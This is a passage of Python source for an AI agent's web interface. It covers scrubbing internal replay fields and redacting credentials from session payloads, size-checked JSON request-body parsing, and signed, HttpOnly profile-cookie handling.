    """Scrub only the snapshot's real message/tool-call arrays.

    A live tool's ``args`` dictionary is intentionally opaque.  In particular,
    ``tool_calls[].args.messages[]`` is ordinary business input even though the
    field name happens to be ``messages``; it is not a transcript container.
    """
    if not isinstance(snapshot, dict):
        return _copy_json_value(snapshot)
    result = _copy_json_value(snapshot)
    if isinstance(snapshot.get("messages"), list):
        result["messages"] = _scrub_message_records(snapshot["messages"])
    if isinstance(snapshot.get("tool_calls"), list):
        result["tool_calls"] = _scrub_tool_call_records(snapshot["tool_calls"])
    return result


def scrub_internal_replay_fields(
    value,
    *,
    preserve_message_api_content: bool = False,
    message_records: bool | None = None,
):
    """Copy runtime data and scrub aliases at authoritative schema positions.

    ``message_records`` selects the shape of a bare list (messages versus
    session-level tool calls).  A session-shaped dictionary follows only its
    named ``messages``, ``context_messages``, ``tool_calls``, and
    ``runtime_journal_snapshot`` fields.  No generic key-name recursion is
    performed, so arbitrary nested tool arguments remain byte-for-byte intact.
    The Agent boundary may retain a message record's trusted ``api_content``;
    public/import boundaries use the default, stripping it everywhere.
    """
    if isinstance(value, list):
        if message_records is False:
            return _scrub_tool_call_records(value)
        return _scrub_message_records(
            value,
            preserve_api_content=preserve_message_api_content,
        )
    if not isinstance(value, dict):
        return _copy_json_value(value)
    result = _copy_json_value(value)
    for key, child in value.items():
        if key in {"messages", "context_messages"} and isinstance(child, list):
            result[key] = _scrub_message_records(
                child,
                preserve_api_content=preserve_message_api_content,
            )
        elif key == "tool_calls" and isinstance(child, list):
            result[key] = _scrub_tool_call_records(child)
        elif key == "runtime_journal_snapshot" and isinstance(child, dict):
            result[key] = _scrub_runtime_journal_snapshot(child)
    return result


def _public_message_projection(message, *, _enabled: bool, _active_turn_token=None):
    """Return one public transcript message without internal replay fields."""
    is_active = (
        isinstance(message, dict)
        and message.get("role") == "user"
        and _active_turn_token is not None
        and message.get("_active_turn_token") == _active_turn_token
    )
    message = scrub_internal_replay_fields([message], message_records=True)[0]
    if not isinstance(message, dict):
        return _redact_value(message, _enabled=_enabled)
    item = {}
    allow_native_image = message.get("role") == "user"
    for key, value in message.items():
        if key in _PUBLIC_MESSAGE_INTERNAL_FIELDS:
            continue
        if allow_native_image and key == "content" and isinstance(value, list):
            item[key] = [
                _redact_message_content_part(part, _enabled=_enabled)
                for part in value
            ]
        else:
            item[key] = _redact_value(value, _enabled=_enabled)
    if is_active:
        item["_active_turn_user"] = True
    return item


def _redact_messages(messages, *, _enabled: bool, _active_turn_token=None):
    if not isinstance(messages, list):
        return _redact_value(messages, _enabled=_enabled)
    return [
        _public_message_projection(
            message,
            _enabled=_enabled,
            _active_turn_token=_active_turn_token,
        )
        for message in messages
    ]


def _redact_tool_calls(tool_calls, *, _enabled: bool):
    scrubbed = scrub_internal_replay_fields(tool_calls, message_records=False)
    return _redact_value(scrubbed, _enabled=_enabled)


def _redact_nested_message_containers(value, *, _enabled: bool):
    """Redact only the runtime snapshot's authoritative message arrays."""
    scrubbed = scrub_internal_replay_fields(value)
    if not isinstance(scrubbed, dict):
        return _redact_value(scrubbed, _enabled=_enabled)
    result = {}
    for key, child in scrubbed.items():
        if key in {"messages", "context_messages"} and isinstance(child, list):
            result[key] = _redact_messages(child, _enabled=_enabled)
        elif key == "tool_calls" and isinstance(child, list):
            result[key] = _redact_tool_calls(child, _enabled=_enabled)
        elif key == "runtime_journal_snapshot" and isinstance(child, dict):
            result[key] = _redact_nested_message_containers(child, _enabled=_enabled)
        else:
            result[key] = _redact_value(child, _enabled=_enabled)
    return result


def public_session_projection(session_dict: dict) -> dict:
    """Return a public session payload with redaction and alias stripping.

    Callers use this for every response/export/SSE session payload.  It never
    mutates the in-memory session or the caller's dictionary.
    """
    result = redact_session_data(session_dict)
    from api.gateway_chat import gateway_session_chat_read_only_reason

    result.pop("chat_read_only_reason", None)
    result.pop("chat_read_only_can_connect", None)
    result.pop("chat_via_gateway_session", None)
    from api.gateway_sessions import configured, config_for_session, external_session
    from api.gateway_chat import webui_gateway_chat_enabled
    config = config_for_session(result) if external_session(result) else None
    if config is not None and webui_gateway_chat_enabled(config) and configured(result, config):
        result["chat_via_gateway_session"] = True
    reason = gateway_session_chat_read_only_reason(result, config_data=config)
    if reason:
        result["chat_read_only_reason"] = reason
        if external_session(result):
            result["chat_read_only_can_connect"] = True
    return result


def strip_public_internal_fields(value, *, message_records: bool = False):
    """Deep-copy imported records through the shared schema scrubber.

    JSON import uses this before constructing or saving a ``Session``.  The
    Five replay aliases belong to a message/content-part/tool-call/function
    record itself; matching names inside user content or tool arguments are
    ordinary JSON and must be preserved.  This is intentionally independent of
    the credential-redaction setting: caller-supplied provider sidecars must
    never become durable WebUI session state.
    """
    return scrub_internal_replay_fields(value, message_records=message_records)


def _copy_json_value(value):
    """Deep-copy JSON-shaped data without applying message-field filtering."""
    if isinstance(value, dict):
        return {key: _copy_json_value(child) for key, child in value.items()}
    if isinstance(value, list):
        return [_copy_json_value(child) for child in value]
    return value


def redact_session_data(session_dict: dict) -> dict:
    """Redact credentials in the public session response without mutation."""
    from api.config import load_settings
    _enabled = bool(load_settings().get("api_redact_enabled", True))
    if not isinstance(session_dict, dict):
        return {}
    result = {}
    from api.process_event_utils import build_active_turn_token
    _active_turn_token = build_active_turn_token(session_dict.get("active_stream_id"), session_dict.get("pending_started_at"))
    for key, value in session_dict.items():
        if key in _PUBLIC_MESSAGE_INTERNAL_FIELDS:
            continue
        if key == 'title' and isinstance(value, str):
            result[key] = _redact_text(value, _enabled=_enabled)
        elif key in {'messages', 'context_messages'}:
            result[key] = _redact_messages(value, _enabled=_enabled, _active_turn_token=_active_turn_token)
        elif key == 'tool_calls' and isinstance(value, list):
            result[key] = _redact_tool_calls(value, _enabled=_enabled)
        elif key in {'todo_state', 'runtime_journal_snapshot'}:
            result[key] = _redact_nested_message_containers(value, _enabled=_enabled)
        else:
            # Operational fields (workspace path, ids, config, timestamps, etc.)
            # are NOT credential-masked: a valid workspace path may legitimately
            # contain a credential-shaped component, and masking it would corrupt
            # the authoritative value the client echoes back on the next send.
            # Deep-copy them through unchanged (only transcript-bearing fields
            # above carry free-form user/model text worth redacting).
            result[key] = _copy_json_value(value)
    return result


def read_body(handler) -> dict:
    """Read and JSON-parse a POST request body (capped at 20MB)."""
    raw_length = handler.headers.get('Content-Length', 0)
    try:
        length = int(raw_length)
    except (TypeError, ValueError):
        try:
            handler.close_connection = True
        except Exception:
            pass
        raise ValueError(f'Invalid Content-Length: {raw_length!r}')
    if length < 0:
        try:
            handler.close_connection = True
        except Exception:
            pass
        raise ValueError(f'Invalid Content-Length: {length}')
    if length > MAX_BODY_BYTES:
        try:
            handler.close_connection = True
        except Exception:
            pass
        raise ValueError(f'Request body too large ({length} bytes, max {MAX_BODY_BYTES})')
    raw = handler.rfile.read(length) if length else b'{}'
    # A body-optional endpoint (e.g. DELETE /api/mcp/servers/{name}) may send a
    # whitespace-only body; treat it like an empty body ({}) rather than a 400,
    # matching the pre-#7336 lenient behavior for that shape (see gate finding).
    if not raw.strip():
        return {}
    try:
        parsed = _json.loads(raw)
    except Exception:
        raise ValueError('Invalid JSON body') from None
    if not isinstance(parsed, dict):
        raise ValueError('JSON body must be an object')
    return parsed


# ── Profile cookie helpers (issue #798) ─────────────────────────────────────

PROFILE_COOKIE_NAME = 'hermes_profile'
_PROFILE_COOKIE_ENV = 'HERMES_WEBUI_PROFILE_COOKIE_NAME'
_LEGACY_PROFILE_COOKIE_ENV = 'WEBUI_PROFILE_COOKIE_NAME'
_legacy_profile_cookie_warned = False


def get_profile_cookie_name() -> str:
    """Return the cookie name used to persist the active WebUI profile.

    Honours ``HERMES_WEBUI_PROFILE_COOKIE_NAME`` so multiple WebUI instances
    sharing a hostname (different ports) can use distinct profile-cookie names
    instead of trampling each other; browsers scope cookies by host, not
    host+port (RFC 6265). The original ``WEBUI_PROFILE_COOKIE_NAME`` is still
    honoured as a deprecated fallback (warned once per process, since this is
    called on every request).
    """
    name = os.getenv(_PROFILE_COOKIE_ENV, '').strip()
    if name:
        return name
    legacy = os.getenv(_LEGACY_PROFILE_COOKIE_ENV, '').strip()
    if legacy:
        global _legacy_profile_cookie_warned
        if not _legacy_profile_cookie_warned:
            logger.warning(
                '%s is deprecated; use %s instead.',
                _LEGACY_PROFILE_COOKIE_ENV,
                _PROFILE_COOKIE_ENV,
            )
            _legacy_profile_cookie_warned = True
        return legacy
    return PROFILE_COOKIE_NAME


def get_profile_cookie(handler) -> str | None:
    """Extract and authenticate the active-profile cookie value.

    When WebUI auth is enabled, the profile cookie is treated as an
    authorization input for profile-scoped routes. Require it to be signed for
    the current auth session so clients cannot forge ``hermes_profile`` to
    impersonate another profile. In no-auth deployments, keep the historical
    plain profile-name cookie behavior.
    """
    # Same tolerant read as the auth cookie: a foreign cookie on a shared host/domain must
    # not hide this one, or a profile switch silently does not stick (see read_cookie).
    from api.auth import read_cookie

    raw_val = read_cookie(handler, get_profile_cookie_name())
    if not raw_val:
        return None

    from api.profiles import _PROFILE_ID_RE

    def _valid_profile_name(val: str) -> bool:
        return val == 'default' or bool(_PROFILE_ID_RE.fullmatch(val))

    try:
        from api.auth import is_auth_enabled, parse_cookie, verify_profile_cookie_value
        if is_auth_enabled():
            val = verify_profile_cookie_value(raw_val, parse_cookie(handler))
            return val if val and _valid_profile_name(val) else None
    except Exception:
        logger.warning("Failed to verify active profile cookie", exc_info=True)
        return None

    # No-auth mode: the cookie is a per-browser UI preference, not an authz
    # boundary, so retain the legacy plain profile-name format.
    return raw_val if _valid_profile_name(raw_val) else None


def build_profile_cookie(name: str, handler=None, *, session_cookie_value: str | None = None) -> str:
    """Build a Set-Cookie header value for the active-profile cookie.

    Always persist the selected profile in the cookie, including 'default'.
    Clearing the cookie causes the backend to fall back to process-global
    _active_profile, which can unexpectedly switch clients back to another
    profile.

    Set HttpOnly because the UI reads the active profile from
    /api/profile/active JSON and does not need to access this cookie via
    document.cookie.
    """
    import http.cookies as _hc
    cookie = _hc.SimpleCookie()
    cookie_name = get_profile_cookie_name()
    value = name
    # Guard against a future call site silently emitting an UNSIGNED profile
    # cookie while auth is enabled (which a client could then... not forge, but
    # it would weaken the binding). If auth is on we require a handler so the
    # cookie is bound to the session. (#4023 Opus hardening.)
    try:
        from api.auth import is_auth_enabled
        _auth_on = is_auth_enabled()
    except Exception:
        _auth_on = False
    if _auth_on and handler is None:
        if session_cookie_value is None:
            raise RuntimeError("build_profile_cookie requires a request handler when auth is enabled (to bind the profile cookie to the session)")
    if session_cookie_value is not None:
        try:
            from api.auth import sign_profile_cookie_value
            value = sign_profile_cookie_value(name, session_cookie_value)
        except Exception as exc:
            logger.warning("Failed to sign active profile cookie", exc_info=True)
            raise RuntimeError("could not sign active profile cookie") from exc
    elif handler is not None:
        try:
            from api.auth import is_auth_enabled, parse_cookie, sign_profile_cookie_value
            if is_auth_enabled():
                value = sign_profile_cookie_value(name, parse_cookie(handler))
        except Exception as exc:
            logger.warning("Failed to sign active profile cookie", exc_info=True)
            raise RuntimeError("could not sign active profile cookie") from exc
    cookie[cookie_name] = value
    cookie[cookie_name]['path'] = '/'
    cookie[cookie_name]['httponly'] = True
    cookie[cookie_name]['samesite'] = 'Lax'
    return cookie[cookie_name].OutputString()


def clear_profile_cookie(handler) -> None:
    import http.cookies as _hc

    cookie = _hc.SimpleCookie()
    cookie_name = get_profile_cookie_name()
    cookie[cookie_name] = ''
    cookie[cookie_name]['path'] = '/'
    cookie[cookie_name]['httponly'] = True
    cookie[cookie_name]['samesite'] = 'Lax'
    cookie[cookie_name]['max-age'] = '0'
    handler.send_header('Set-Cookie', cookie[cookie_name].OutputString())
